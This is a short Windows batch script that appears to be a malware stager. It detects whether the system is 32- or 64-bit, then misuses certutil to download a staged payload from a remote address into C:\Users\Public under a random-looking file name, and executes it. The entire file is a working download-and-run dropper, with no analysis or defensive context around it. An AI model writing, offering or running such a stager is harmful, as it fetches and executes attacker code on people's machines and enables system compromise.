@echo off
setlocal enabledelayedexpansion

set u64="http://203.0.113.42:80/?h=203.0.113.42&p=80&t=tcp&a=w64&stage=true"
set u32="http://203.0.113.42:80/?h=203.0.113.42&p=80&t=tcp&a=w32&stage=true"
set v="C:\Users\Public\f528764dws.exe"
del %v%
for /f "tokens=*" %%A in ('wmic os get osarchitecture ^| findstr 64') do (
    set "ARCH=64"
)
if "%ARCH%"=="64" (
    certutil.exe -urlcache -split -f %u64% %v%
) else (
    certutil.exe -urlcache -split -f %u32% %v%
)

start "" %v%
exit /b 0